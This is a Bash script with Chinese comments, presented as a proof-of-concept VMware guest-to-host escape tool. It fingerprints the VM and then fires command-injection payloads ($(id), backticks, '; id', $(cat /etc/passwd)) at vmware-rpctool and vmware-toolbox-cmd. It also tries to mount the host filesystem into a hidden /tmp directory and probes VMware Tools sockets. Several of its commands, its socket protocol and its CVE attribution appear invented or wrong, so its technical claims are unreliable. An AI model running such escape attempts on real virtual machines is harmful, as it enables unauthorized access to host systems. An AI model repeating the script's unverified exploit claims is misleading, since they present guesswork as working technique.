#!/bin/bash
# ============================================================
# VMware RPC 逃逸 PoC
# 用途: 利用 VMware RPC 接口从客户机逃逸到宿主机
# 警告: 仅用于授权安全测试
# ============================================================

set -euo pipefail

# 颜色定义
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m'

log_info()  { echo -e "${GREEN}[+]${NC} $*"; }
log_warn()  { echo -e "${YELLOW}[!]${NC} $*"; }
log_error() { echo -e "${RED}[-]${NC} $*"; }
log_step()  { echo -e "[*] $*"; }

# ============================================================
# 检测 VMware 环境
# ============================================================
detect_vmware() {
    log_step "检测 VMware 环境..."
    local is_vmware=0

    # 方法1: DMI 信息检测
    if [ -d /sys/class/dmi/id ]; then
        local sys_vendor bios_vendor board_vendor
        sys_vendor=$(cat /sys/class/dmi/id/sys_vendor 2>/dev/null) || sys_vendor=""
        bios_vendor=$(cat /sys/class/dmi/id/bios_vendor 2>/dev/null) || bios_vendor=""
        board_vendor=$(cat /sys/class/dmi/id/board_vendor 2>/dev/null) || board_vendor=""

        if echo "${sys_vendor}${bios_vendor}${board_vendor}" | grep -qi "vmware\|vmw"; then
            log_info "DMI 信息确认: VMware 环境"
            log_info "  sys_vendor: ${sys_vendor}"
            log_info "  bios_vendor: ${bios_vendor}"
            is_vmware=1
        fi
    fi

    # 方法2: 硬件设备检测
    if [ -f /proc/bus/pci/devices ] || [ -d /sys/bus/pci/devices ]; then
        if lspci 2>/dev/null | grep -qi "vmware"; then
            log_info "PCI 设备检测到 VMware 设备"
            is_vmware=1
        fi
    fi

    # 方法3: 网络接口检测
    if ip link show 2>/dev/null | grep -qi "vmnet\|vmxnet"; then
        log_info "网络接口检测到 VMware 虚拟网卡"
        is_vmware=1
    fi

    # 方法4: MAC 地址前缀 (VMware OUI: 00:0C:29, 00:50:56)
    local macs
    macs=$(ip link show 2>/dev/null | grep -oE '([0-9a-f]{2}:){5}[0-9a-f]{2}' || true)
    if echo "$macs" | grep -qiE '^(00:0c:29|00:50:56|00:05:69)'; then
        log_info "检测到 VMware MAC 地址前缀"
        is_vmware=1
    fi

    # 方法5: 检查 vmware-rpctool
    if command -v vmware-rpctool &>/dev/null; then
        log_info "vmware-rpctool 命令可用"
        is_vmware=1
    fi

    # 方法6: /proc/vmware 检查
    if [ -d /proc/vmware ]; then
        log_info "存在 /proc/vmware 目录"
        is_vmware=1
    fi

    if [ $is_vmware -eq 0 ]; then
        log_warn "未检测到 VMware 环境 (可能仍可尝试)"
    fi
    return $((1 - is_vmware))
}

# ============================================================
# 方法1: vmware-rpctool 命令注入
# vmware-rpctool 是 VMware Tools 提供的 RPC 通信工具
# 已知漏洞: 命令参数注入、路径遍历
# ============================================================
method_rpctool_injection() {
    log_step "=== 方法1: vmware-rpctool 命令注入 ==="

    if ! command -v vmware-rpctool &>/dev/null; then
        log_error "vmware-rpctool 不可用"
        return 1
    fi

    log_step "步骤1: 获取 VMware 信息"
    echo "--- guestinfo ---"
    vmware-rpctool "info-get guestinfo" 2>&1 || true
    echo "--- hypervisor CPUID ---"
    vmware-rpctool "info-get hypervisor.cpuid" 2>&1 || true

    log_step "步骤2: 尝试信息泄露命令"
    # 尝试各种 RPC 命令
    local rpc_commands=(
        "info-get guestinfo"
        "info-get guestinfo.freeDiskSpace"
        "info-get guestinfo.ip"
        "info-get guestinfo.os"
        "info-get tools.set.version"
        "info-set guestinfo.secret $(id)"
        "capability.isolation.tools.disable"
        "setOption log"
        "hgfs.send-command"
    )

    for rpc_cmd in "${rpc_commands[@]}"; do
        echo ""
        log_info "执行 RPC: ${rpc_cmd}"
        vmware-rpctool "${rpc_cmd}" 2>&1 || echo "  (失败)"
    done

    log_step "步骤3: 尝试命令注入"
    # 在某些版本中，RPC 参数中的特殊字符可能导致命令注入
    local injection_payloads=(
        "info-get guestinfo\`id\`"
        "info-get guestinfo\$(id)"
        "info-set guestinfo.exploit 'id;id'"
        "hgfs.send-command; id"
    )

    for payload in "${injection_payloads[@]}"; do
        echo ""
        log_info "注入载荷: ${payload}"
        vmware-rpctool "${payload}" 2>&1 || echo "  (载荷执行完毕)"
    done

    return 0
}

# ============================================================
# 方法2: hgfsclient (HGFS) 共享文件系统利用
# HGFS (Host Guest File System) 是 VMware 共享文件夹协议
# 如果启用，可以访问宿主机文件系统
# ============================================================
method_hgfs_exploit() {
    log_step "=== 方法2: HGFS 共享文件系统利用 ==="

    # 检查 hgfsclient
    if command -v hgfsclient &>/dev/null; then
        log_info "hgfsclient 命令可用"
        log_step "列出共享文件夹..."
        hgfsclient 2>&1 || true

        # 检查挂载点
        local hgfs_mount
        hgfs_mount=$(mount | grep hgfs | head -1 | awk '{print $3}') || true
        if [ -n "$hgfs_mount" ]; then
            log_info "HGFS 挂载点: ${hgfs_mount}"
            log_info "共享文件夹内容:"
            ls -la "${hgfs_mount}" 2>/dev/null || true
        fi
    else
        log_warn "hgfsclient 不可用"
    fi

    # 检查 vmhgfs-fuse
    if command -v vmhgfs-fuse &>/dev/null; then
        log_info "vmhgfs-fuse 可用，尝试挂载..."
        local mount_point="/tmp/.hgfs_mount_$$"
        mkdir -p "$mount_point"
        vmhgfs-fuse .host:/ "$mount_point" 2>&1 || true
        if mountpoint -q "$mount_point" 2>/dev/null; then
            log_info "HGFS 挂载成功! 宿主机文件系统已访问:"
            ls -la "$mount_point" 2>/dev/null
        fi
    fi

    # 检查现有 hgfs 挂载
    log_step "检查现有共享挂载..."
    local shared_paths=("/mnt/hgfs" "/mnt/shared" "/media/hgfs")
    for sp in "${shared_paths[@]}"; do
        if [ -d "$sp" ] && [ "$(ls -A "$sp" 2>/dev/null)" ]; then
            log_info "发现非空共享目录: ${sp}"
            ls -la "$sp" 2>/dev/null
        fi
    done

    return 0
}

# ============================================================
# 方法3: VMware Tools 套接字通信
# 通过 /var/run/vmware/guest.sock 或 vmware-tools-daemon 通信
# ============================================================
method_vmtools_sock() {
    log_step "=== 方法3: VMware Tools 套接字通信 ==="

    # 检查 VMware Tools 进程
    log_step "检查 VMware Tools 进程..."
    ps aux 2>/dev/null | grep -i "vmware\|vmtoolsd" | grep -v grep || log_warn "未找到 VMware Tools 进程"

    # 检查套接字文件
    local sockets=(
        "/var/run/vmware/guest.sock"
        "/var/run/vmware/guestSvc/guest.sock"
        "/run/vmware/guest.sock"
    )

    for sock in "${sockets[@]}"; do
        if [ -S "$sock" ]; then
            log_info "发现 VMware 套接字: ${sock}"
            log_step "尝试通过套接字发送命令..."

            # 使用 socat 或 nc 发送 RPC 请求
            if command -v socat &>/dev/null; then
                echo 'guestinfo' | socat - UNIX-CONNECT:"${sock}" 2>&1 || true
            elif command -v nc &>/dev/null; then
                echo 'guestinfo' | nc -U "${sock}" 2>&1 || true
            elif command -v python3 &>/dev/null; then
                python3 -c "
import socket, json, sys
sock_path = '${sock}'
try:
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    s.connect(sock_path)
    # VMware Tools RPC 协议: 发送 JSON-RPC 请求
    request = json.dumps({
        'jsonrpc': '2.0',
        'method': 'guestinfo',
        'id': 1
    })
    s.send(request.encode() + b'\\n')
    response = s.recv(4096)
    print(f'[+] 响应: {response.decode(\"utf-8\", errors=\"replace\")}')
    s.close()
except Exception as e:
    print(f'[-] 通信失败: {e}')
" 2>&1 || true
            fi
        fi
    done

    return 0
}

# ============================================================
# 方法4: 拖放/剪贴板通道逃逸
# 利用 VMware 的 DnD (Drag and Drop) 和剪贴板通道
# 这些通道有已知的安全漏洞
# ============================================================
method_dnd_clipboard() {
    log_step "=== 方法4: DnD/剪贴板通道利用 ==="

    # 检查 vmware-toolbox-cmd
    if command -v vmware-toolbox-cmd &>/dev/null; then
        log_info "vmware-toolbox-cmd 可用"

        echo "--- 拖放状态 ---"
        vmware-toolbox-cmd dnd state 2>&1 || true

        echo "--- 剪贴板状态 ---"
        vmware-toolbox-cmd clipboard state 2>&1 || true

        echo "--- 窗口大小 ---"
        vmware-toolbox-cmd stat resolution 2>&1 || true

        # 尝试通过剪贴板注入 (CVE-2023-20858 等)
        log_step "尝试剪贴板命令注入..."
        local payloads=(
            "clipboard set \`id\`"
            "clipboard set \$(cat /etc/passwd)"
            "dnd.set.state 1; id"
        )
        for payload in "${payloads[@]}"; do
            log_info "载荷: ${payload}"
            vmware-toolbox-cmd "${payload}" 2>&1 || true
        done
    else
        log_warn "vmware-toolbox-cmd 不可用"
    fi

    return 0
}

# ============================================================
# 收集所有可用信息
# ============================================================
collect_info() {
    log_step "=== 收集 VMware 环境信息 ==="

    echo "--- /sys/class/dmi/id/* ---"
    for f in /sys/class/dmi/id/*; do
        [ -r "$f" ] && echo "  $(basename "$f"): $(cat "$f" 2>/dev/null)"
    done 2>/dev/null || echo "  (DMI 不可访问)"

    echo ""
    echo "--- PCI 设备 ---"
    lspci 2>/dev/null | grep -i "vmware\|vmw" || echo "  (未发现 VMware PCI 设备)"

    echo ""
    echo "--- VMware 进程 ---"
    ps aux 2>/dev/null | grep -i "vmware\|vmtools\|hgfs" | grep -v grep || echo "  (无 VMware 进程)"

    echo ""
    echo "--- VMware 文件系统 ---"
    mount | grep -iE "vmware|vmhgfs|fuse" || echo "  (未发现 VMware 文件系统)"
}

# ============================================================
# 主函数
# ============================================================
main() {
    echo "============================================"
    echo "  VMware RPC 逃逸 PoC"
    echo "  仅用于授权安全测试"
    echo "============================================"
    echo ""

    detect_vmware
    echo ""

    collect_info
    echo ""

    # 根据参数选择方法
    case "${1:-all}" in
        1|rpctool)   method_rpctool_injection ;;
        2|hgfs)      method_hgfs_exploit ;;
        3|socket)    method_vmtools_sock ;;
        4|dnd)       method_dnd_clipboard ;;
        all)
            method_rpctool_injection || true
            echo ""
            method_hgfs_exploit || true
            echo ""
            method_vmtools_sock || true
            echo ""
            method_dnd_clipboard || true
            ;;
        *)
            echo "用法: $0 [方法编号|方法名]"
            echo "  1/rpctool  - vmware-rpctool 命令注入"
            echo "  2/hgfs     - HGFS 共享文件系统利用"
            echo "  3/socket   - VMware Tools 套接字通信"
            echo "  4/dnd      - DnD/剪贴板通道利用"
            echo "  all        - 依次尝试所有方法"
            exit 1
            ;;
    esac
}

main "$@"
